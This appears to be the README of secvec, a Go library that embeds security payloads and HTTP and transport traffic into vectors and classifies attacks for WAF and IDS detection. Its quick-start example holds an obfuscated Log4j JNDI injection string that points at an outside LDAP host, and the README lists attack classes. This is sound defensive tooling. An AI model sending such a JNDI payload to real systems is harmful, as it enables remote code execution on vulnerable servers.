# secvec (v2)

`secvec`（`github.com/yaklang/secvec`）是一个**纯 Go 标准库实现、零外部依赖、单协程串行执行、高可解释**的安全载荷、HTTP 交互与底层传输流量向量化（Security Embedding）及轻量级分类学习引擎。

它完全不依赖任何外部深度学习或推理框架（**`go.mod` 零第三方依赖、无 CGO、无 ONNX/Python 运行时**），专为 WAF、IDS/NDR 流量探针、MITM 代理审计、蜜罐聚类分析与 AI 黑客防护打造：将任意参数 Payload、HTTP Request/Response 双向报文及 L4/TLS/DNS/会话时序遥测统一编码进**协议栈三层嵌套套娃向量空间**：

$$\text{PVec}(64) \subset \text{PVec2x}(128) \subset \text{PVec4x}(256)$$

支持**多分辨率串行漏斗（`CascadeFunnel`）、上下文感知消误报、CWE / MITRE ATT&CK 分类、纯 Go 模型训练与动态升降级（`Downgrade`/`Upgrade`）、`.svmodel`（v2/v1 兼容）导出重载、免重训小样本增量学习以及无监督自动聚类打标**。

---

## 核心特性（v2 架构）

- **绝对纯净铁律**：`go.mod` 无任何第三方依赖，`CGO_ENABLED=0` 跨平台直接编译；默认严格单协程确定性串行执行（零后台 goroutine 派生）。
- **协议栈三层套娃向量与严格前缀恒等**：
  - **`PVec` (`[64]float32`，兼容 v1 别名 `Vec64`)**：`[0..63]` L7 核心 Payload 层（含 3 遍有界 URL/HTML/Unicode/MySQL 内联注释/Log4j `${lower:...}` 展开与 Base64 内窥解码）。
  - **`PVec2x` (`[128]float32`)**：在 `PVec` 后扩展 `[64..87]` 细分漏洞子原语 + **自然语句/技术文档/合规 URL/合规 JWT 硬负例抑制器**，以及 `[88..127]` **HTTP 应用协议与请求/响应交互层**（同时产出“单参数 + 所属 HTTP 上下文 `PVec2x`”与“整包聚合 `PVec2x`”）。
  - **`PVec4x` (`[256]float32`)**：在 `PVec2x` 后扩展 `[128..191]` **L4 传输分片/微 Chunk 拆分/TCP 慢速耗尽/TLS 指纹与 DGA 域名/C2 抖动心跳/AI 黑客推理停顿节奏/DNS 隐蔽隧道/Redis-JRMP-SMB 原生二进制魔数**，以及 `[192..255]` **64 桶多尺度字节与跳字（Skip-gram）宽幅全息指纹**。
  - **比特级前缀恒等（Tier-Local Scaling）**：每个 64 维层块独立计算与块内定标，`p4x.To2x() == p2x`、`p2x.ToPVec() == pvec` 乃至归一化后的 `u4x.To2x() == u2x` 均满足**比特级恒等**；`pvec.Upgrade2x()` / `Upgrade4x()` 自动零填充正交子空间并将未采集协议存在掩码位置 `0`。
- **全透明可解释性白皮书**：哪些维度人类可直读（`whitebox`）、哪些是半可解释转移频谱（`greybox`）、哪些是机器全息指纹（`opaque`）及每一维的数学公式均完整记录在 **[`docs/DIMENSIONS.md`](./docs/DIMENSIONS.md)** 中，并由单元测试 `TestDimensionDocSync` 自动强制同步。
- **真实攻防数据集与实战教程**：**[`examples/`](./examples/)** 目录内置从 [`yaklang/hack-skills`](https://github.com/yaklang/hack-skills) 与 [`PayloadsAllTheThings`](https://github.com/swisskyrepo/PayloadsAllTheThings) 抽取的真实攻击载荷、业务难负例与全栈 HTTP/传输层流量数据集及 3 个可直接 `go run` 的渐进式教程。
- **动态维度模型与套娃训练器**：
  - 支持 `64 / 128 / 256` 动态维度混合分类器（层内独立 Fisher 判别加权 + 类内多原型球面 K-Means++ + Hard-Negative Focal Loss + 套娃前缀联合正则 MLP + 温度校准）；
  - 支持 `Model.Downgrade(64)` 无损裁剪边缘极速初筛模型、`Model.Upgrade(256)` 零填充扩展高阶协议维度继续增量学习；
  - `.svmodel v2` 紧凑 Gzip + SHA-256 校验模型格式，**100% 向后兼容读取 v1 `.svmodel`**。

---

## 安装

```bash
go get github.com/yaklang/secvec
```

---

## 256 维三层套娃可解释性分布总览

> 逐维完整算法、抗绕过细节与公式推导请阅读：**[`docs/DIMENSIONS.md`（256 维可解释性标注与算法白皮书）](./docs/DIMENSIONS.md)**

| 向量类型 | 维度范围 | 覆盖协议栈层级 | 白盒直读 (`whitebox`) | 灰盒频谱 (`greybox`) | 机器指纹 (`opaque`) | 白盒可解释占比 | SQ8 量化体积 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| **`PVec` (`Vec64`)** | `[0..63]` (64d) | L7 核心 Payload 层 | **40 维** (`[0..39]`) | **8 维** (`[40..47]`) | **16 维** (`[48..63]`) | **62.5%** | **64 B** |
| **`PVec2x`** | `[0..127]` (128d) | `PVec` + 扩展载荷抑制器 + HTTP 应用交互层 | **86 维** (`+46`：`[64..79]`, `[88..117]`) | **10 维** (`+2`：`[118..119]`) | **32 维** (`+16`：`[80..87]`, `[120..127]`) | **67.2%** | **128 B** |
| **`PVec4x`** | `[0..255]` (256d) | `PVec2x` + L4/TLS/时序/底层协议 + 宽桶全息层 | **134 维** (`+48`：`[128..175]`) | **26 维** (`+16`：`[176..191]`) | **96 维** (`+64`：`[192..255]`) | **52.3%** | **256 B** |

---

## Holdout 真实泛化精度评测（3,910 条零模板重叠基准集）

所有预置模型均在严格**按种子模板隔离（Zero Template Overlap）**的训练集与未见 Holdout 集上评测，涵盖多态编码绕过正例与高迷惑业务难负例（含 `select ... from`、`update`、`union`、`script`、`onload`、`eval`、`admin` 的中英文自然语句、技术文档、GraphQL、标准签名 JWT 与复杂公网 URL）：

| 评测模型与维度层级 | Holdout 样本数 | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | 正常样本误报率 (Benign FPR) | 高迷惑难负例误报率 (Hard-Neg FPR) |
| --- | --- | --- | --- | --- | --- | --- |
| `Standalone PVec (64d)` | 483 | 94.00% | 0.9227 | 0.9492 | **0.00%** (0/140) | **0.00%** (0/55) |
| `m128.Downgrade(64d)`（套娃降级） | 483 | 95.24% | 0.9377 | **0.9601** | **0.00%** (0/140) | **0.00%** (0/55) |
| **`Matryoshka PVec2x (128d)`（默认预置）** | 483 | **98.34%** | **0.9780** | **0.9903** | **0.00%** (0/140) | **0.00%** (0/55) |
| `Full-Stack PVec4x (256d)` | 483 | 95.24% | 0.9413 | **0.9820** | **0.00%** (0/140) | **0.00%** (0/55) |
| **`HTTP RequestClass (128d)`** | 420 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/340) | — |
| **`HTTP ResponseClass (128d)`** | 210 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/150) | — |
| **`HTTP TrafficClass (128d)`** | 210 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/90) | — |
| **`Transport WireClass (256d)`** | 48 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/6) | **0.00%** (0/6) |

---

## 快速上手

> 完整可运行代码与真实数据集请直接体验：**[`examples/`](./examples/README.md)**
> - `go run ./examples/01_explain_tiers`
> - `go run ./examples/02_train_and_eval`
> - `go run ./examples/03_http_and_wire_pipeline`

### 1. 三层套娃向量计算、白盒解释与跨档攻击判别

```go
package main

import (
	"fmt"
	"github.com/yaklang/secvec"
)

func main() {
	payload := "${${lower:j}ndi:${lower:l}dap://198.51.100.8:1389/Exploit}"
	p1 := secvec.EmbedPayloadString(payload)   // 64d PVec
	p2 := secvec.EmbedPayload2xString(payload) // 128d PVec2x
	p4 := secvec.EmbedPayload4xString(payload) // 256d PVec4x

	// 严格比特级前缀恒等: true, true
	fmt.Println("Prefix Identity:", p4.To2x() == p2, p2.ToPVec() == p1)
	fmt.Println("白盒摘要:", p2.FormatSummary(5))

	// 128d 预置模型无缝兼容 64d / 128d / 256d 输入，也可一键 Downgrade(64)
	pm, _ := secvec.DefaultPayloadModel()
	pred := pm.Predict2x(p2)
	fmt.Printf("判定=%s Attack=%v Conf=%.3f CWE=%s ATT&CK=%s\n",
		pred.Label, pred.IsAttack, pred.Confidence, pred.Meta.CWE, pred.Meta.AttackID)
	for _, d := range pred.TopDrivers {
		fmt.Printf("  [Tier-%d d=%d] %s(%s)=%.2f contrib=%.2f\n",
			d.Tier, d.Index, d.Name, d.CNName, d.Value, d.Contribution)
	}
}
```

### 2. 全栈串行漏斗管线（`64d -> 128d 上下文消误报 -> 256d 传输层威胁`）

```go
eng, _ := secvec.NewDefaultEngine()

// 同时传入原始 HTTP 请求、响应与可选的 L4/TLS/DNS/会话时序 WireInput
rep := eng.AnalyzeFullStack(rawReqBytes, rawRespBytes, secvec.FlowMeta{LatencyMs: 25}, wireInput)

fmt.Println("HTTP 请求角色:", rep.RequestVerdict.Label)
fmt.Println("HTTP 响应定性:", rep.ResponseVerdict.Label, rep.ResponseVerdict.Meta.CWE)
fmt.Println("HTTP 双向流量:", rep.TrafficVerdict.Label)
if rep.Vec4x != nil {
	fmt.Println("L4/TLS/时序定性:", rep.WireVerdict.Label, rep.WireVerdict.Confidence)
}
for _, hit := range rep.ParamHits {
	fmt.Printf("恶意参数 [%s:%s] -> %s (%s / %s, conf=%.2f)\n",
		hit.Location, hit.Name, hit.Verdict.Label, hit.Verdict.Meta.CWE, hit.Verdict.Meta.AttackID, hit.Verdict.Confidence)
}
```

### 3. 模型从零训练、动态升降级、在线增量学习与 `.svmodel` 持久化

```go
// 1. 纯 Go 训练 128d 套娃分类器（含难负例 Focal Loss 与温度校准）
cfg := secvec.DefaultTrainConfig(secvec.SpacePayload)
cfg.InputDim = secvec.DimPVec2x
model, _ := secvec.Train(trainSamples, cfg)

// 2. 动态裁剪为 64d 边缘初筛模型，或升级为 256d 全栈模型
edge64, _ := model.Downgrade(secvec.DimPVec)
full256, _ := model.Upgrade(secvec.DimPVec4x)
_, _ = edge64, full256

// 3. 免重训毫秒级增量吸收新型漏洞家族并导出带 SHA-256 校验的 .svmodel
_ = model.LearnIncrementalSlice(secvec.ClassMeta{
	Name: "CustomZeroDay_RCE", IsAttack: true, Severity: 4, CWE: "CWE-94", AttackID: "T1190",
}, [][]float32{newExploitVec2x[:]}, 2)
_ = model.SaveFile("custom_v2.svmodel")
```

---

## 预置四层分类体系一览

1. **`PayloadClass`（16 类攻击向量 + 8 类正常形态锚点，直出 CWE & MITRE ATT&CK）**：
   - `AtkSQLi` (`CWE-89`)、`AtkXSS` (`CWE-79`)、`AtkCMDi` (`CWE-78`)、`AtkPathTraversal` (`CWE-22`)、`AtkSSTI` (`CWE-1336`)、`AtkSSRF` (`CWE-918`)、`AtkDeserialization` (`CWE-502`)、`AtkJNDI` (`CWE-917`)、`AtkXXE` (`CWE-611`)、`AtkCodeWebShell` (`CWE-94`)、`AtkNoSQLiLDAPi` (`CWE-943`)、`AtkCRLF` (`CWE-113`)、`AtkOpenRedirect` (`CWE-601`)、`AtkAuthTamper` (`CWE-287`)、`AtkPromptInjection` (`CWE-1427`)、`SuspiciousObfuscation` (`CWE-693`)
   - 正常锚点：`BenignNumeric`、`BenignAlphaIdent`、`BenignHashUUID`、`BenignTokenB64`、`BenignStructured`、`BenignURIPath`、`BenignContact`、`BenignNaturalText`
2. **HTTP 应用交互层（`128d PVec2x`）**：
   - `RequestClass`：`ReqAuthLogin`、`ReqAdminControl`、`ReqDataQuery`、`ReqBulkExport`、`ReqFileUpload`、`ReqDebugMetadata`、`ReqWebhookRPC`、`ReqStaticAsset`
   - `ResponseClass`：`RespNormalAPI`、`RespNormalPage`、`RespAuthDenied`、`RespBizError`、`RespStackTraceLeak`、`RespSecretConfigLeak`、`RespDirListing`、`RespCmdEcho`、`RespAbnormalDump`
   - `TrafficClass`：`TfcNormalUser`、`TfcNormalAPIClient`、`TfcReconScan`、`TfcCredentialBrute`、`TfcExploitBlocked`、`TfcExploitSucceeded`、`TfcSensitiveLeak`、`TfcAIAgentProbe`
3. **传输 / TLS / 会话时序 / 原生协议层（`256d PVec4x WireClass`）**：
   - `WireNormal`、`WireFragmentBypass`（TCP 微小分片/微 Chunk 拆分绕过）、`WireC2Beacon`（低抖动周期心跳/DGA/自签 TLS）、`WireDNSTunnel`（高熵长标签 DNS 隐蔽隧道）、`WireSlowDoS`（Slowloris/极小窗口连接耗尽）、`WireRawProtoExploit`（Redis RESP/Java JRMP/JDWP/SMB/SOCKS 原生流利用）、`WireReconSweep`（高频 SYN/RST 或高 4xx 横向测绘）、`WireAIAgentSession`（大模型推理停顿 + 隐藏线索精准追击）

---

## 吞吐量、带宽与体积基准（Apple Silicon arm64, `CGO_ENABLED=0`）

```text
BenchmarkEmbedPVec64              8,176 ns/op    0 B/op    0 allocs/op  (~122,300 vec/s/core)
BenchmarkEmbedPVec2x128          11,946 ns/op    0 B/op    0 allocs/op   (~83,700 vec/s/core)
BenchmarkEmbedWire4x256          13,775 ns/op   15.17 MB/s               (~72,600 vec/s/core)
BenchmarkDissectHTTPFlow2x128    23,027 ns/op   13.07 MB/s               (~43,400 flows/s/core)
BenchmarkCascadeFunnelFastScalar  2,790 ns/op  480 B/op    2 allocs/op  (~358,400 QPS/core)
```

- **水平扩展带宽折算**：单核标量漏斗初筛达 **`35.8 万 QPS`**（16 核无锁并行超 **`570 万 QPS`**）；单核完整 HTTP 报文解剖向量化 **`4.34 万 flows/s`**，按典型 `1.8 KB` 生产 HTTP 事务折算，16 核节点线速吞吐可达 **`~10.0 Gbps`**。
- **内置全套 5 个预训练模型总体积**：合计约 **`289 KB`**（`payload` + `request` + `response` + `traffic` + `wire`，可通过 `go generate ./...` 一键确定性重训练并执行 Holdout 精度门禁校验）。

## License

MIT License
